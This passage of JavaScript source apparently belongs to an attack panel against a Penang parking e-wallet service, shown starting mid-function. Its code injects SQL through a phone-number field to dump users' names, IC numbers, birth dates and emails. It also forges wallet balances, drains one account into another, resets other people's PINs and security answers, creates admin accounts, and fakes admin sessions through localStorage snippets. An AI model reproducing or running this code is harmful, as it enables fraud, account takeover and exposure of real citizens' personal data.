  const n = parseInt($('#histN').value) || 25;
  const out = $('#histOut'); out.innerHTML = '<div class="loading"><span class="spinner"></span> querying…</div>';
  try {
    if (kind === 't') {
      const hex = [...new TextEncoder().encode('+' + ACC.msisdn)].map(b => b.toString(16).padStart(2, '0')).join('');
      const rows = await sqlRows('pre_paid_txn_date,pre_paid_txn_time,pre_paid_txn,pre_paid_txn_amt,pre_paid_account_balance,6,7', `pre_paid_history WHERE pre_paid_account=0x${hex}`, n);
      out.innerHTML = rows.length ? tblKeys(rows, ['nombor_telefon', 'nama', 'nombor_ic', 'tarikh_lahir', 'email'], ['date', 'time', 'txn', 'amount', 'balance after']) : '<div class="muted">none</div>';
    } else {
      const rows = await sqlRows('payment_date,payment_time,payment_charges,payment_paid,payment_status,6,payment_vehicle', `payment WHERE payment_phone='${ACC.msisdn}'`, n);
      out.innerHTML = rows.length ? tblKeys(rows, ['nombor_telefon', 'nama', 'nombor_ic', 'tarikh_lahir', 'email', 'baki_ewallet'], ['date', 'time', 'charge', 'paid', 'status', 'vehicle']) : '<div class="muted">none</div>';
    }
  } catch (e) { out.innerHTML = '<span class="pill bad">error</span> ' + esc(e.message); }
}

/* ---- PIN ---- */
function accPinModal() {
  openModal('PIN', `
    <label class="lbl">PIN</label>
    <div class="row"><input id="pinVal" placeholder="PIN digits" inputmode="numeric"><button class="btn" onclick="pinTest()">Test PIN</button><button class="btn primary" onclick="pinReset()">Set new PIN</button></div>
    <div class="small muted" style="margin-top:6px">Test = quiryUserId PHONE,PIN,I · Set = PHONE,PIN,U then verified with ,I. Server accepts 4+ digits (app keyboard stops at 8).</div>
    <div id="pinOut" style="margin-top:8px"></div>`);
}
async function pinTest() {
  const pin = $('#pinVal').value.trim(); if (!/^\d{4,}$/.test(pin)) { $('#pinOut').innerHTML = '<span class="pill bad">4+ digits only</span>'; return; }
  try {
    const r = await mobPostText('/ParkinAddOn/parkin/rest/quiryUserId', `${ACC.msisdn},${pin},I`);
    const st = Array.isArray(r) && r[0] ? r[0].perStatus : JSON.stringify(r);
    $('#pinOut').innerHTML = st === '00000' ? '<span class="pill ok">PIN correct — login would succeed</span>' : `<span class="pill bad">wrong PIN (${esc(st)})</span>`;
  } catch (e) { $('#pinOut').innerHTML = '<span class="pill bad">error</span> ' + esc(e.message); }
}
async function pinReset() {
  const pin = $('#pinVal').value.trim(); if (!/^\d{4,}$/.test(pin)) { $('#pinOut').innerHTML = '<span class="pill bad">4+ digits only</span>'; return; }
  try {
    const r = await mobPostText('/ParkinAddOn/parkin/rest/quiryUserId', `${ACC.msisdn},${pin},U`);
    const st = Array.isArray(r) && r[0] ? r[0].perStatus : JSON.stringify(r);
    if (st !== '00000') { $('#pinOut').innerHTML = `<span class="pill bad">failed (${esc(st)})</span>`; return; }
    const c = await mobPostText('/ParkinAddOn/parkin/rest/quiryUserId', `${ACC.msisdn},${pin},I`);
    const st2 = Array.isArray(c) && c[0] ? c[0].perStatus : JSON.stringify(c);
    $('#pinOut').innerHTML = `<span class="pill ok">PIN set &amp; verified (${esc(st2)})</span>`;
  } catch (e) { $('#pinOut').innerHTML = '<span class="pill bad">error</span> ' + esc(e.message); }
}

/* ---- force balance ---- */
function accBalanceModal() {
  const cur = parseFloat(ACC.prof.baki_ewallet) || 0;
  openModal('Force balance', `
    <div class="small muted">current ${rm(cur)} · cap RM 200.00 · room ${rm(Math.max(0, 200 - cur))}</div>
    <div class="row" style="margin-top:8px">
      <select id="balMode" onchange="balPreview()"><option value="a">add</option><option value="s">subtract</option><option value="e">exact</option></select>
      <input id="balAmt" placeholder="amount RM" inputmode="decimal" oninput="balPreview()">
    </div>
    <div class="chips">${[10, 20, 50, 100].map(v => `<span class="chip" onclick="document.getElementById('balAmt').value='${v}';document.getElementById('balMode').value='a';balPreview()">+${v}</span>`).join('')}</div>
    <label class="lbl">write style</label>
    <div class="row">
      <label class="small"><input type="radio" name="balKind" value="plain" checked> plain overwrite</label>
      <label class="small"><input type="radio" name="balKind" value="trace"> with ledger line</label>
    </div>
    <div id="balLead" class="small" style="margin-top:6px"></div>
    <div class="mfoot"><button class="btn ghost" onclick="closeModal()">Cancel</button><button class="btn primary" id="balGo" onclick="balApply()">Apply</button></div>
    <div id="balOut" style="margin-top:8px"></div>`);
}
function balPreview() {
  const cur = parseFloat(ACC.prof.baki_ewallet) || 0;
  const amt = parseFloat($('#balAmt').value), mode = $('#balMode').value;
  const el = $('#balLead'); if (!el) return;
  if (isNaN(amt)) { el.textContent = ''; return; }
  let nw = mode === 'a' ? cur + amt : mode === 's' ? cur - amt : amt;
  el.innerHTML = `wallet: ${rm(cur)} → <b>${rm(nw)}</b>` + (nw > 200 ? ' <span class="pill bad">over RM 200 cap</span>' : '');
}
async function balApply() {
  const mode = $('#balMode').value, amt = parseFloat($('#balAmt').value);
  const out = $('#balOut'), btn = $('#balGo'), lead = $('#balLead');
  if (isNaN(amt) || amt < 0) { out.innerHTML = '<span class="pill bad">bad amount</span>'; return; }
  const cur = parseFloat(ACC.prof.baki_ewallet) || 0;
  let nw = mode === 'a' ? cur + amt : mode === 's' ? cur - amt : amt;
  if (nw < 0) nw = 0;
  if (nw > 200) { out.innerHTML = '<span class="pill bad">exceeds wallet cap RM 200</span>'; return; }
  const kind = (document.querySelector('input[name=balKind]:checked') || {}).value || 'plain';
  const p = ACC.prof, ledger = ACC.msisdn;
  const base = {
    act: 'transfer', phoneNumber: ledger, name: p.nama, icNumber: p.nombor_ic, dob: p.tarikh_lahir, email: p.email,
    phoneNumberTransfer: ledger, nameTransfer: p.nama, idnoTransfer: p.nombor_ic, dobTransfer: p.tarikh_lahir, emailTransfer: p.email,
    tutupakaunValue: 0, userid: 1
  };
  let params;
  if (kind === 'trace') { const delta = Math.abs(nw - cur); params = { ...base, ewalletBalance: delta, balcTransfer: nw - delta }; }
  else params = { ...base, ewalletBalance: nw, balcTransfer: 0 };
  if (lead) lead.innerHTML = `wallet: ${rm(cur)} → <b>${rm(nw)}</b>`;
  out.innerHTML = '<div class="small" style="color:var(--amber)"><span class="spinner"></span> Writing the new balance… please wait, this can take a few seconds</div>';
  if (btn) { btn.disabled = true; btn.innerHTML = '<span class="spinner"></span> Applying…'; }
  try {
    await adminGet('/admin/readUpdateProfileTransfer.php', params);
    out.innerHTML = '<span class="pill ok">done</span> <span class="small muted">balance written → ' + rm(nw) + ', refreshing…</span>';
    toast('balance written → ' + rm(nw), 'ok');
    setTimeout(async () => { closeModal(); await loadAccount(); }, 900);
  } catch (e) {
    out.innerHTML = '<span class="pill bad">error</span> ' + esc(e.message);
    if (btn) { btn.disabled = false; btn.textContent = 'Apply'; }
  }
}

/* ---- transfer / drain ---- */
function accTransferModal() {
  openModal('Transfer to another account', `
    <div class="small muted">sender = current account. receiver needs only phone + IC (looked up).</div>
    <label class="lbl">Receiver phone</label><input id="trPhone" placeholder="0123456789" style="width:100%">
    <label class="lbl">Amount RM</label><input id="trAmt" placeholder="10.00" inputmode="decimal" style="width:100%">
    <div class="small" style="color:var(--amber);margin-top:6px">⚠ the sender is debited TWICE, the receiver credited once (known bug).</div>
    <div class="mfoot"><button class="btn ghost" onclick="closeModal()">Cancel</button><button class="btn primary" onclick="doTransfer()">Transfer</button></div>
    <div id="trOut" style="margin-top:8px"></div>`);
}
async function doTransfer() {
  const to = toLocal($('#trPhone').value), amt = parseFloat($('#trAmt').value);
  if (!to || isNaN(amt) || amt <= 0) { $('#trOut').innerHTML = '<span class="pill bad">bad input</span>'; return; }
  try {
    const p2 = await adminGet('/admin/readUpdateProfile.php', { act: 'list', pn: to });
    if (!Array.isArray(p2) || !p2.length) { $('#trOut').innerHTML = '<span class="pill bad">receiver not found</span>'; return; }
    if (!confirm(`Transfer RM ${amt.toFixed(2)} to ${p2[0].nama} (${to})? sender debited twice.`)) return;
    const r = await mobGet('/ParkinProject/parkin/rest/eWalletTransferV3', { senderPhoneNo: ACC.msisdn, icNo: ACC.ic, receiverPhoneNo: toMsisdn(to), transferAmount: amt, majlisId: 1 });
    const st = deep(r, 'collection.dtoClass.perStatus');
    $('#trOut').innerHTML = `<span class="pill ok">perStatus ${esc(st ?? JSON.stringify(r).slice(0, 60))}</span>`;
    await loadAccount();
  } catch (e) { $('#trOut').innerHTML = '<span class="pill bad">error</span> ' + esc(e.message); }
}
function accDrainModal() {
  openModal('Drain account into another', `
    <div class="small muted">source is this account; target is credited with source+target, then source is zeroed.</div>
    <label class="lbl">Target phone (empty = this account)</label><input id="drPhone" placeholder="0123456789" style="width:100%">
    <div class="mfoot"><button class="btn ghost" onclick="closeModal()">Cancel</button><button class="btn primary" onclick="doDrain()">Drain</button></div>
    <div id="drOut" style="margin-top:8px"></div>`);
}
async function doDrain() {
  const to = toLocal($('#drPhone').value || ACC.phone);
  const out = $('#drOut'); out.innerHTML = '<span class="spinner"></span>';
  try {
    const p2 = await adminGet('/admin/readUpdateProfile.php', { act: 'list', pn: to });
    if (!Array.isArray(p2) || !p2.length) { out.innerHTML = '<span class="pill bad">target not found</span>'; return; }
    const src = parseFloat(ACC.prof.baki_ewallet) || 0, dst = parseFloat(p2[0].baki_ewallet) || 0, sum = src + dst;
    if (src === 0) { out.innerHTML = '<span class="pill bad">source already empty</span>'; return; }
    if (!confirm(`Move ${rm(src)} → ${to} (new target balance ${rm(sum)})?`)) return;
    const t = p2[0];
    const tr = { act: 'transfer', phoneNumber: to, name: t.nama, icNumber: t.nombor_ic, dob: t.tarikh_lahir, email: t.email, ewalletBalance: sum,
      phoneNumberTransfer: to, nameTransfer: t.nama, idnoTransfer: t.nombor_ic, dobTransfer: t.tarikh_lahir, emailTransfer: t.email,
      balcTransfer: 0, tutupakaunValue: 0, userid: 1 };
    await adminGet('/admin/readUpdateProfileTransfer.php', tr);
    // zero source
    const s = ACC.prof;
    const z = { act: 'transfer', phoneNumber: ACC.msisdn, name: s.nama, icNumber: s.nombor_ic, dob: s.tarikh_lahir, email: s.email, ewalletBalance: 0,
      phoneNumberTransfer: ACC.msisdn, nameTransfer: s.nama, idnoTransfer: s.nombor_ic, dobTransfer: s.tarikh_lahir, emailTransfer: s.email,
      balcTransfer: 0, tutupakaunValue: 0, userid: 1 };
    await adminGet('/admin/readUpdateProfileTransfer.php', z);
    out.innerHTML = '<span class="pill ok">moved</span>';
    await loadAccount();
  } catch (e) { out.innerHTML = '<span class="pill bad">error</span> ' + esc(e.message); }
}

/* ---- security Q / verified ---- */
function accSecurityModal() {
  const part = ACC.part || {};
  openModal('Security question', `
    <div class="small muted">current: question id ${esc(part.nombor_ic || '?')}, answer “${esc((part.tarikh_lahir || '').trim() || '—')}”</div>
    <label class="lbl">New question id (1–10, empty = keep)</label><input id="secQ" placeholder="${esc(part.nombor_ic || '1')}" style="width:100%">
    <label class="lbl">New answer</label><input id="secA" placeholder="answer" style="width:100%">
    <div class="mfoot"><button class="btn ghost" onclick="closeModal()">Cancel</button><button class="btn primary" onclick="doSecurity()">Update</button></div>
    <div id="secOut" style="margin-top:8px"></div>`);
}
async function doSecurity() {
  const q = $('#secQ').value.trim() || (ACC.part && ACC.part.nombor_ic) || '1';
  const a = $('#secA').value.trim();
  if (!a) { $('#secOut').innerHTML = '<span class="pill bad">answer required</span>'; return; }
  try {
    const r = await mobGet('/ParkinProject/parkin/rest/updatePartSecurityQuestion', { obuPhone: ACC.msisdn, securityQue: q, securityAns: a });
    $('#secOut').innerHTML = '<span class="pill ok">perStatus ' + esc(JSON.stringify(r && r[0] ? r[0].perStatus : r)) + '</span>';
    await loadAccount();
  } catch (e) { $('#secOut').innerHTML = '<span class="pill bad">error</span> ' + esc(e.message); }
}
async function accVerified() {
  openModal('Verification / deletion', '<div class="loading"><span class="spinner"></span> checking…</div>');
  try {
    const v = await mobGet('/ParkinProject/parkin/rest/InqVerifiedAccStatus', { partObuPhoneNo: ACC.msisdn });
    const d = await mobGet('/ParkinAddOn/parkin/rest/getParticularNewDeletion', { phoneNo: ACC.msisdn });
    openModal('Verification / deletion', `
      <div class="kv">
        <div class="k">verified flag</div><div>${esc(v && v[0] ? v[0].partVerifiedSts : JSON.stringify(v))} (0 = not eKYC verified)</div>
        <div class="k">deletion check</div><div>${esc(d && d[0] ? d[0].perStatus : JSON.stringify(d))}</div>
      </div>`);
  } catch (e) { openModal('Verification / deletion', '<span class="pill bad">error</span> ' + esc(e.message)); }
}

/* ---- monthly pass ---- */
async function accPassModal() {
  openModal('Monthly pass', '<div class="loading"><span class="spinner"></span> loading passes…</div>', true);
  try {
    const list = await adminGet('/admin/readUpdatePasBulanan.php', { act: 'list', phoneValue: ACC.phone });
    const rows = await sqlRows('month_paid_yearmth,month_paid_plate_no,month_paid_majlis,month_paid_price,monthly_ref_no,month_paid_status,7', `monthly_pass WHERE month_paid_obu='${ACC.msisdn}'`, 20);
    let html = '<h3>Back-office passes</h3>' + (Array.isArray(list) && list.length ? tblAuto(list) : '<div class="muted">none</div>');
    html += '<h3 style="margin-top:12px">Monthly pass rows (DB)</h3>' + (rows.length
      ? tblKeys(rows, ['nombor_telefon', 'nama', 'nombor_ic', 'tarikh_lahir', 'email', 'baki_ewallet'], ['YYMM', 'plate', 'majlis', 'price', 'ref', 'status'])
      : '<div class="muted">none</div>');
    openModal('Monthly pass', html, true);
  } catch (e) { openModal('Monthly pass', '<span class="pill bad">error</span> ' + esc(e.message), true); }
}

/* ---- snippet ---- */
function snippetFor(maj) {
  const a = ADMINS[maj];
  return [
    `localStorage.setItem('session_user_type','99');`,
    `localStorage.setItem('session_user_role','99');`,
    `localStorage.setItem('session_user_majlis','${maj}');`,
    `localStorage.setItem('session_user_id','${a.id}');`,
    `localStorage.setItem('session_user_name','${a.name}');`,
    `localStorage.setItem('session_user_phone','${a.phone}');`,
    `localStorage.setItem('session_user_email','${a.email}');`,
    `localStorage.setItem('session_token','x');`,
    `location.hash='#/home'; location.reload();`
  ].join('\n');
}
function copyText(t) { navigator.clipboard ? navigator.clipboard.writeText(t).then(() => toast('copied', 'ok'), () => toast('copy failed', 'err')) : toast('no clipboard', 'err'); }
function showSnippet(maj) {
  const s = snippetFor(maj);
  $('#snippetOut').innerHTML = `<code class="snippet" id="snipCode">${esc(s)}</code>
    <div class="row" style="margin-top:8px"><button class="btn sm" onclick="copyText(document.getElementById('snipCode').textContent)">📋 Copy</button></div>`;
}
function accSnippetModal() {
  openModal('Portal session snippet', `
    <p class="small muted" style="margin-top:0">Paste in DevTools console on pspadmin.penang.my after the normal login, then F5. (The header buttons do this automatically.)</p>
    <div class="btngrid"><button class="btn" onclick="showSnippet('MBPP')">MBPP</button><button class="btn" onclick="showSnippet('MPSP')">MBSP</button></div>
    <div id="snippetOut" style="margin-top:8px"></div>`);
}

/* ============================================================ TOOLS */
function sqlLenUpdate() {
  const t = $('#sqlText'); if (!t) return;
  const el = $('#sqlLen'); if (!el) return;
  try {
    const { sel, frm } = parseSql(t.value);
    const p = buildPayload(sel, frm, 25);
    el.textContent = `payload ${p.length}/195 chars`;
    el.style.color = p.length > 195 ? 'var(--red)' : 'var(--muted)';
  } catch (e) { el.textContent = ''; }
}
function parseSql(txt) {
  let s = String(txt || '').trim().replace(/;+\s*$/, '');
  let sel, frm = '';
  const m = /^select\s+([\s\S]+?)\s+from\s+([\s\S]+)$/i.exec(s);
  if (m) { sel = m[1]; frm = m[2].replace(/^from\s+/i, ''); }
  else sel = s.replace(/^select\s+/i, '');
  return { sel, frm };
}
async function runSql() {
  const out = $('#sqlOut');
  try {
    const { sel, frm } = parseSql($('#sqlText').value);
    if (!frm) throw new Error('need: SELECT cols FROM table WHERE …');
    const payload = buildPayload(sel, frm, 25);
    if (payload.length > 195) throw new Error(`payload too long (${payload.length} > 195): ${payload}`);
    out.innerHTML = `<div class="small muted mono" style="word-break:break-all;margin-bottom:6px">${esc(payload)}</div><div class="loading"><span class="spinner"></span> querying…</div>`;
    const rows = await adminGet('/admin/readUpdateProfile.php', { act: 'list', pn: payload });
    out.innerHTML = `<div class="small muted mono" style="word-break:break-all;margin-bottom:6px">${esc(payload)}</div>` + (Array.isArray(rows) && rows.length ? tblAuto(rows) : '<div class="muted">(no rows)</div>');
    sqlLenUpdate();
  } catch (e) { out.innerHTML = '<span class="pill bad">error</span> ' + esc(e.message); }
}

async function createAdmin() {
  const id = $('#naId').value.trim();
  if (!/^[A-Za-z0-9]{5,7}$/.test(id)) { toast('id must be 5–7 letters/digits', 'err'); return; }
  const name = $('#naName').value.trim() || 'PSP ADMIN', mail = $('#naMail').value.trim(), tel = $('#naTel').value.trim(),
    dept = $('#naDept').value.trim() || 'PGR', role = $('#naRole').value, maj = $('#naMajlis').value;
  const src = maj === 'MPSP' ? 'PSPMBSP' : 'PSPMBPP';
  const out = $('#naOut'); out.innerHTML = '<span class="spinner"></span> working…';
  try {
    const aclRows = await adminGet('/admin/readaccessmenubo.php', { majlis: maj, status1: '1', status2: '1', id: src, process: '1', usertype: role, path: 'home' });
    const aclText = (Array.isArray(aclRows) ? aclRows : []).filter(r => r.ubm_grouping === 'YES').map(r => r.ubm_code).join('/') || '0/1';
    const pairs = [['id', id], ['name', name], ['email', mail], ['noTel', tel], ['status', '1'], ['majlis', maj], ['jenispengguna', role], ['userId', src], ['jabatan', dept]]
      .map(([k, v]) => k + '=' + encodeURIComponent(v));
    pairs.push('arrTambah2=' + aclText); // raw: '/' must not be %2F-escaped (proxy 1 KB limit)
    const u = CFG.ADMIN + '/admin/insertuserid2.php?' + pairs.join('&');
    const r = await jfetch(u, { headers: { 'x-api-key': CFG.KEY } });
    try { await adminGet('/admin/updateTukarKataLaluanAdmin.php', { majlis: maj, user_id: id, email: mail, jenispengguna: role }); } catch (e) {}
    out.innerHTML = '<span class="pill ok">created</span> ' + esc(JSON.stringify(r).slice(0, 200));
  } catch (e) { out.innerHTML = '<span class="pill bad">error</span> ' + esc(e.message); }
}

/* ============================================================ PORTAL one-click login */
function portalLogin(majlis) {
  const a = ADMINS[majlis]; if (!a) return;
  const set = (k, v) => localStorage.setItem(k, v);
  set('session_token', 'x');
  set('session_user_id', a.id);
  set('session_user_name', a.name);
  set('session_user_phone', a.phone);
  set('session_user_email', a.email);
  set('session_user_type', '99');
  set('session_user_role', '99');
  set('session_user_majlis', majlis);
  window.open('portal/index.html#/home', '_blank');
}

/* ============================================================ nav / theme / init */
function showTab(name) {
  $$('nav.tabs button').forEach(b => b.classList.toggle('on', b.dataset.tab === name));
  ['plate', 'account', 'tools'].forEach(t => $('#tab-' + t).classList.toggle('hide', t !== name));
  localStorage.setItem('psp_tab', name);
}
function toggleTheme() {
  const el = document.documentElement;
  const next = el.dataset.theme === 'light' ? 'dark' : 'light';
  el.dataset.theme = next;
  localStorage.setItem('psp_theme', next);
  $('#themeBtn').textContent = next === 'light' ? '☀️' : '🌙';
}
(function init() {
  if (localStorage.getItem('psp_theme') === 'light') { document.documentElement.dataset.theme = 'light'; $('#themeBtn').textContent = '☀️'; }
  const pl = localStorage.getItem('psp_plate'); if (pl) $('#plateInput').value = pl;
  const ph = localStorage.getItem('psp_phone'); if (ph) $('#phoneInput').value = ph;
  const st = localStorage.getItem('psp_staff'); if (st && $('#staffId')) $('#staffId').value = st;
  showTab(localStorage.getItem('psp_tab') || 'plate');
  renderRecent();
  const t = $('#sqlText'); if (t) t.addEventListener('input', sqlLenUpdate);
  sqlLenUpdate();
})();
